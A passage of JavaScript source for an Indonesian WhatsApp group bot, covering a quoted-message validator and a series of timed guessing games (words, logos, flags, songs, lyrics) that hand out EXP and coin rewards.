          } catch {
            errors.push(`messageParamsJson ɪɴᴠᴀʟɪᴅ JSON → ɴᴀᴛɪᴠᴇ ꜰʟᴏᴡ ᴛɪᴅᴀᴋ ᴀᴋᴀɴ ʙᴇᴋᴇʀᴊᴀ`)
          }
          ;(nf.buttons || []).forEach((b, i) => {
            try { JSON.parse(b.buttonParamsJson) } catch {
              errors.push(`ɴᴀᴛɪᴠᴇ ʙᴜᴛᴛᴏɴ [${i+1}] buttonParamsJson ɪɴᴠᴀʟɪᴅ JSON`)
            }
          })
        }

        // === CEK INTERACTIVE MESSAGE ===
        if (qType === 'interactiveMessage') {
          const im = qObj
          if (!im.body?.text && !im.header) warnings.push(`interactiveMessage ᴛᴀɴᴘᴀ body/header → ᴋᴏꜱᴏɴɢ ᴅɪ ᴜɪ`)
          if (im.footer?.text?.length > 60) warnings.push(`footer ᴛᴇʀʟᴀʟᴜ ᴘᴀɴᴊᴀɴɢ → ᴅɪᴘᴏᴛᴏɴɢ ᴡᴀ`)
        }

        // === CEK MESSAGE SIZE ===
        const rawSize = JSON.stringify(quoted).length
        if (rawSize > 64000) errors.push(`ᴜᴋᴜʀᴀɴ ᴘᴇꜱᴀɴ ${rawSize} ʙʏᴛᴇꜱ > 64KB → ᴅɪᴛᴏʟᴀᴋ ᴡᴀ`)
        else if (rawSize > 32000) warnings.push(`ᴜᴋᴜʀᴀɴ ᴘᴇꜱᴀɴ ${rawSize} ʙʏᴛᴇꜱ — ʙᴇꜱᴀʀ, ᴘᴏᴛᴇɴꜱɪ ꜱʟᴏᴡ`)

        // === BUILD OUTPUT ===
        const errLines = []
        errLines.push(`╭─[ ✦ *ᴍꜱɢ ᴇʀʀᴏʀ ᴀɴᴀʟʏꜱᴛ* ]`)
        errLines.push(`│ ⬡ ᴛɪᴘᴇ : \`${qType}\``)
        errLines.push(`│ ⬡ ꜱɪᴢᴇ : \`${rawSize} ʙʏᴛᴇꜱ\``)
        errLines.push(`│`)

        if (info.length) {
          errLines.push(`│ ⬡ *ɪɴꜰᴏ*`)
          info.forEach(i => errLines.push(`│   ⬡ ✦ ${i}`))
          errLines.push(`│`)
        }
        if (errors.length) {
          errLines.push(`│ ⬡ *ᴇʀʀᴏʀ* (${errors.length})`)
          errors.forEach(e => errLines.push(`│   ⬡ 🔴 ${e}`))
          errLines.push(`│`)
        }
        if (warnings.length) {
          errLines.push(`│ ⬡ *ᴡᴀʀɴɪɴɢ* (${warnings.length})`)
          warnings.forEach(w => errLines.push(`│   ⬡ 🟡 ${w}`))
          errLines.push(`│`)
        }
        if (!errors.length && !warnings.length) {
          errLines.push(`│ ⬡ ✅ ᴛɪᴅᴀᴋ ᴀᴅᴀ ᴍᴀꜱᴀʟᴀʜ ᴛᴇʀᴅᴇᴛᴇᴋꜱɪ`)
          errLines.push(`│`)
        }

        errLines.push(`╰─⬣`)
        await reply(sock, jid, errLines.join('\n'), msg)
        await reactDone()
        break
      }

      // ═══════════════════════════════════════════
      //  🎮  GAME CASES — ELYNN BOT
      // ═══════════════════════════════════════════

      //---------------------[ OUTGAME ] -----------------------\\

      case 'outgame': {
        const ag = getActiveGame(jid)
        if (!ag) return reply(sock, jid, `> ⬣ ɢᴀ ᴀᴅᴀ ɢᴀᴍᴇ ᴀᴋᴛɪꜰ ᴅɪ ꜱɪɴɪ ʙʀᴏ`, msg)
        if (ag.starter !== sender) return reply(sock, jid, `> ⬣ _ᴄᴜᴍᴀ ʏᴀɴɢ ᴍᴜʟᴀɪ ɢᴀᴍᴇ ʏᴀɴɢ ʙɪꜱᴀ ꜱᴛᴏᴘ_`, msg)
        clearGame(jid)
        await reply(sock, jid, `> 乂 *ɢᴀᴍᴇ ᴅɪʜᴇɴᴛɪᴋᴀɴ*\n> ⬡ ɢᴀᴍᴇ ᴅɪ ꜱᴛᴏᴘ ꜱᴀᴍᴀ @${sender.split('@')[0]}`, msg)
        break
      }

      // ── helper inline untuk game tebak (text answer) ──
      // dipake di processCommand handler, bukan case
      // Semua case di bawah: cek dulu ada game aktif atau ga

      //---------------------[ TEBAKKATA ] -----------------------\\

      case 'tebakkata': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('tebakkata')
          const reward = rollReward('tebakkata')
          // data.soal = deskripsi lengkap (misal "Kartu, Tongkat, Kelinci, Burung")
          // Seluruh soal itu clue utama. Clue ke-2 = hint huruf jawaban (X _ _ _)
          const clue1 = data.soal
          const _jawStr = Array.isArray(data.jawaban) ? data.jawaban[0] : String(data.jawaban)
          const clue2Hint = _jawStr.split('').map((c, i) => i === 0 ? c : '_').join(' ')

          const caption = `╭─[ 🔤 *ᴛᴇʙᴀᴋ ᴋᴀᴛᴀ* ]\n│ ⬡ *ᴄʟᴜᴇ:* ${clue1}\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ᴋᴇᴛɪᴋ ᴊᴀᴡᴀʙᴀɴ ʟᴀɴɢꜱᴜɴɢ ʏᴀ!_`
          await reply(sock, jid, caption, msg)

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ᴄʟᴜᴇ ᴋᴇ-2:* \`${clue2Hint}\` (${_jawStr.length} ʜᴜʀᴜꜰ)` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴ: *${data.jawaban}*` })
          }, 40000)

          gameState.set(jid, { type: 'tebakkata', jawaban: _jawStr, jawabanArr: Array.isArray(data.jawaban) ? data.jawaban : [_jawStr], starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ ᴀᴍʙɪʟ ꜱᴏᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ TEBAKKALIMAT ] -----------------------\\

      case 'tebakkalimat': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('tebakkalimat')
          const reward = rollReward('tebakkalimat')
          const soalTampil = data.soal

          const caption = `╭─[ 📝 *ᴛᴇʙᴀᴋ ᴋᴀʟɪᴍᴀᴛ* ]\n│ ⬡ *ꜱᴏᴀʟ:* ${soalTampil}\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ɪꜱɪ ᴛɪᴛɪᴋ-ᴛɪᴛɪᴋɴʏᴀ!_`
          await reply(sock, jid, caption, msg)

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            const hint = data.jawaban.trim()[0] + '...'
            await sock.sendMessage(jid, { text: `> 💡 *ʜɪɴᴛ:* ʜᴜʀᴜꜰ ᴀᴡᴀʟ → \`${hint}\`` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴ: *${data.jawaban}*` })
          }, 40000)

          gameState.set(jid, { type: 'tebakkalimat', jawaban: data.jawaban, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ ᴀᴍʙɪʟ ꜱᴏᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ TEBAKJKT ] -----------------------\\

      case 'tebakjkt': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('tebakjkt')
          const reward = rollReward('tebakjkt')

          await sock.sendMessage(jid, {
            image: { url: data.gambar },
            caption: `╭─[ 🇮🇩 *ᴛᴇʙᴀᴋ ᴊᴋᴛ 48* ]\n│ ⬡ ꜱɪᴀᴘᴀ ᴍᴇᴍʙᴇʀ ᴊᴋᴛ48 ɪɴɪ?\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ᴋᴇᴛɪᴋ ɴᴀᴍᴀ ʟᴇɴɢᴋᴀᴘɴʏᴀ!_`,
            contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
          }, { quoted: fakeEventCombo })

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            const hint = data.jawaban.split(' ')[0]
            await sock.sendMessage(jid, { text: `> 💡 *ʜɪɴᴛ:* ɴᴀᴍᴀ ᴅᴇᴘᴀɴ → \`${hint}\`` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${data.jawaban}*` })
          }, 40000)

          gameState.set(jid, { type: 'tebakjkt', jawaban: data.jawaban, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ TEBAKLOGO ] -----------------------\\

      case 'tebaklogo': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('tebaklogo')
          const img = data.data?.image || data.image
          const jawaban = data.data?.jawaban || data.jawaban
          const reward = rollReward('tebaklogo')

          await sock.sendMessage(jid, {
            image: { url: img },
            caption: `╭─[ 🏷️ *ᴛᴇʙᴀᴋ ʟᴏɢᴏ* ]\n│ ⬡ ʟᴏɢᴏ ʙʀᴀɴᴅ/ᴀᴘᴘ ᴀᴘᴀ ɪɴɪ?\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ᴛᴇʙᴀᴋ ʟᴏɢᴏɴʏᴀ!_`,
            contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
          }, { quoted: fakeEventCombo })

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ʜɪɴᴛ:* ᴀᴡᴀʟᴀɴ → \`${jawaban[0]}...\`` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${jawaban}*` })
          }, 40000)

          gameState.set(jid, { type: 'tebaklogo', jawaban, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ TEBAKBENDERA ] -----------------------\\

      case 'tebakbendera': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('tebakbendera')
          const reward = rollReward('tebakbendera')

          await sock.sendMessage(jid, {
            image: { url: data.img },
            caption: `╭─[ 🚩 *ᴛᴇʙᴀᴋ ʙᴇɴᴅᴇʀᴀ* ]\n│ ⬡ ʙᴇɴᴅᴇʀᴀ ɴᴇɢᴀʀᴀ/ᴡɪʟᴀʏᴀʜ ᴍᴀɴᴀ ɪɴɪ?\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ꜱᴇʙᴜᴛ ɴᴀᴍᴀ ɴᴇɢᴀʀᴀ/ᴡɪʟᴀʏᴀʜɴʏᴀ!_`,
            contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
          }, { quoted: fakeEventCombo })

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ʜɪɴᴛ:* ʜᴜʀᴜꜰ ᴀᴡᴀʟ → \`${data.name[0]}...\`` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${data.name}*` })
          }, 40000)

          gameState.set(jid, { type: 'tebakbendera', jawaban: data.name, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ TEBAKKARTUN ] -----------------------\\

      case 'tebakkartun': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('tebakkartun')
          const reward = rollReward('tebakkartun')

          await sock.sendMessage(jid, {
            image: { url: data.img },
            caption: `╭─[ 🎭 *ᴛᴇʙᴀᴋ ᴋᴀʀᴛᴜɴ* ]\n│ ⬡ ᴋᴀʀᴀᴋᴛᴇʀ ᴋᴀʀᴛᴜɴ ꜱɪᴀᴘᴀ ɪɴɪ?\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ᴛᴇʙᴀᴋ ᴋᴀʀᴀᴋᴛᴇʀɴʏᴀ!_`,
            contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
          }, { quoted: fakeEventCombo })

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ʜɪɴᴛ:* ᴀᴡᴀʟᴀɴ ɴᴀᴍᴀ → \`${data.name.split(' ')[0]}\`` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${data.name}*` })
          }, 40000)

          gameState.set(jid, { type: 'tebakkartun', jawaban: data.name, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ TEBAKGAME ] -----------------------\\

      case 'tebakgame': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('tebakgame')
          const reward = rollReward('tebakgame')

          await sock.sendMessage(jid, {
            image: { url: data.img },
            caption: `╭─[ 🎮 *ᴛᴇʙᴀᴋ ɢᴀᴍᴇ* ]\n│ ⬡ ɢᴀᴍᴇ ᴀᴘᴀ ɪɴɪ?\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ᴛᴇʙᴀᴋ ɴᴀᴍᴀ ɢᴀᴍᴇɴʏᴀ!_`,
            contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
          }, { quoted: fakeEventCombo })

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ʜɪɴᴛ:* ᴀᴡᴀʟᴀɴ → \`${data.jawaban[0]}...\`` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${data.jawaban}*` })
          }, 40000)

          gameState.set(jid, { type: 'tebakgame', jawaban: data.jawaban, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ TEBAKGAMBAR ] -----------------------\\

      case 'tebakgambar': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('tebakgambar')
          const reward = rollReward('tebakgambar')

          await sock.sendMessage(jid, {
            image: { url: data.img },
            caption: `╭─[ 🖼️ *ᴛᴇʙᴀᴋ ɢᴀᴍʙᴀʀ* ]\n│ ⬡ *ᴅᴇꜱᴋʀɪᴘꜱɪ:* ${data.deskripsi}\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ᴛᴇʙᴀᴋ ɢᴀᴍʙᴀʀɴʏᴀ!_`,
            contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
          }, { quoted: fakeEventCombo })

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ʜɪɴᴛ:* ᴋᴀᴛᴀ ᴋᴜɴᴄɪ → \`${data.jawaban.split(' ')[0]}\`` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${data.jawaban}*` })
          }, 40000)

          gameState.set(jid, { type: 'tebakgambar', jawaban: data.jawaban, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ TEBAKWARNA ] -----------------------\\

      case 'tebakwarna': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('tebakwarna')
          const reward = rollReward('tebakwarna')

          await sock.sendMessage(jid, {
            image: { url: data.image },
            caption: `╭─[ 🌈 *ᴛᴇʙᴀᴋ ᴡᴀʀɴᴀ* ]\n│ ⬡ ᴀɴɢᴋᴀ ʙᴇʀᴀᴘᴀ ʏᴀɴɢ ᴛᴇʀʟɪʜᴀᴛ?\n│ ⬡ *(ɪꜱʜɪʜᴀʀᴀ ᴄᴏʟᴏʀ ᴛᴇꜱᴛ)*\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ᴋᴇᴛɪᴋ ᴀɴɢᴋᴀɴʏᴀ!_`,
            contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
          }, { quoted: fakeEventCombo })

          const wrongCount = {}
          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${data.correct}*` })
          }, 40000)

          gameState.set(jid, { type: 'tebakwarna', jawaban: data.correct, starter: sender, timer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ TEBAKLAGU ] -----------------------\\

      case 'tebaklagu': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('tebaklagu')
          const reward = rollReward('tebaklagu')

          await sock.sendMessage(jid, {
            audio: { url: data.lagu },
            mimetype: 'audio/mpeg',
            ptt: false,
            caption: `╭─[ 🎵 *ᴛᴇʙᴀᴋ ʟᴀɢᴜ* ]\n│ ⬡ ᴊᴜᴅᴜʟ ʟᴀɢᴜ ᴀᴘᴀ ɪɴɪ?\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ᴋᴇᴛɪᴋ ᴊᴜᴅᴜʟ ʟᴀɢᴜɴʏᴀ!_`
          }, { quoted: fakeEventCombo })

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ʜɪɴᴛ:* ᴀʀᴛɪꜱ → \`${data.artis}\`` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴜᴅᴜʟ: *${data.judul}*\n> ⬡ ᴀʀᴛɪꜱ: *${data.artis}*` })
          }, 40000)

          gameState.set(jid, { type: 'tebaklagu', jawaban: data.judul, artis: data.artis, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ TEBAKLIRIK ] -----------------------\\

      case 'tebaklirik': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('tebaklirik')
          const reward = rollReward('tebaklirik')

          await reply(sock, jid, `╭─[ 🎤 *ᴛᴇʙᴀᴋ ʟɪʀɪᴋ* ]\n│ ⬡ *ʟɪʀɪᴋ:* ${data.soal}\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ɪꜱɪ ᴋᴀᴛᴀ ʏᴀɴɢ ʜɪʟᴀɴɢ!_`, msg)

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ʜɪɴᴛ:* ʜᴜʀᴜꜰ ᴀᴡᴀʟ → \`${data.jawaban[0]}...\`` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${data.jawaban}*` })
          }, 40000)

          gameState.set(jid, { type: 'tebaklirik', jawaban: data.jawaban, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ TEBAKKIMIA ] -----------------------\\

      case 'tebakkimia': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('tebakkimia')
          const reward = rollReward('tebakkimia')
